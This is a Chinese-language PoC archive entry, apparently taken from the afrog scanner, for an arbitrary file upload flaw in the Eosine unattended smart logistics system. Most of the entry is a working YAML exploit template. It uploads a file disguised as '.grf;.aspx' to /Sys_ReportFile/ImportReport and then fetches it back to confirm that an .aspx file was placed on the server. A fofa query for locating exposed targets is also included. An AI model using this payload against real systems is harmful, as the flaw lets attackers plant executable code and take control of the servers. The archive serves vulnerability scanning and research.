---
title: 'eosine-sysreportfile-fileupload: 易思智能物流无人值守系统 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 易思智能物流无人值守系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eosine-sysreportfile-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/a555KIQEVFfZuo75GUP3PqqjYNFNAZZl46jqweDWZVUF7K70eEh71cYkMelTlXQxqtkmAJ5zz1y2dGYfqeAwZ_8U4S2dzRWhvxtyd0Ueu3oPXAbE8JfFoXbmCJheqL26yP5CeVwM-nBdRWi9R98Z7MwJ4RqfMQoQlg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F5.0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2062065.html
- https://blog.csdn.net/hackzkaq/article/details/133172821
- https://www.ddpoc.com/poc/DVB-2023-5050.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9FDownFile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# eosine-sysreportfile-fileupload: 易思智能物流无人值守系统 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a555KIQEVFfZuo75GUP3PqqjYNFNAZZl46jqweDWZVUF7K70eEh71cYkMelTlXQxqtkmAJ5zz1y2dGYfqeAwZ_8U4S2dzRWhvxtyd0Ueu3oPXAbE8JfFoXbmCJheqL26yP5CeVwM-nBdRWi9R98Z7MwJ4RqfMQoQlg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：易思智能物流无人值守系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

易思无人值守智能物流系统是一款集成了人工智能、机器人技术和物联网技术的创新产品。它能够自主完成货物存储、检索、分拣、装载以及配送等物流作业，帮助企业实现无人值守的智能物流运营，提高效率、降低成本，为现代物流行业带来新的发展机遇。易思无人值守智能物流系统/Sys_ReportFile/ImportReport接口处存在文件上传漏洞，攻击者可以通过利用该漏洞获取系统的控制权。fofa: "智能物流无人值守系统"

## PoC

```yaml
id: eosine-sysreportfile-fileupload

info:
  name: 易思智能物流无人值守系统 任意文件上传漏洞
  author: fgz
  severity: critical
  verified: true
  description: |-
    易思无人值守智能物流系统是一款集成了人工智能、机器人技术和物联网技术的创新产品。它能够自主完成货物存储、检索、分拣、装载以及配送等物流作业，帮助企业实现无人值守的智能物流运营，提高效率、降低成本，为现代物流行业带来新的发展机遇。易思无人值守智能物流系统/Sys_ReportFile/ImportReport接口处存在文件上传漏洞，攻击者可以通过利用该漏洞获取系统的控制权。
    fofa: "智能物流无人值守系统"
  reference:
    - https://mp.weixin.qq.com/s/2t5V20W4tTaoeNEdpdIbyw
  tags: eosine,fileupload
  created: 2023/09/18

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)

rules:
  r0:
    request:
      method: POST
      path: /Sys_ReportFile/ImportReport?encode={{randstr}}
      headers:
        X-File-Name: test.grf
        User-Agent: Mozilla/5.0 (Macintosh;T2lkQm95X0c= Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9
        Connection: close
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; .filename=\"test.grf;.aspx\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'aspx')

  r1:
    request:
      method: GET
      path: /GRF/Custom/{{randstr}}.aspx
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_eosine-sysreportfile-fileupload-易思智能物流无人值守系统-任意文件上传漏洞.yaml`](../../pocs/2025/2025_eosine-sysreportfile-fileupload-易思智能物流无人值守系统-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eosine-sysreportfile-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F5.0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2062065.html
- https://blog.csdn.net/hackzkaq/article/details/133172821
- https://www.ddpoc.com/poc/DVB-2023-5050.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9FDownFile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
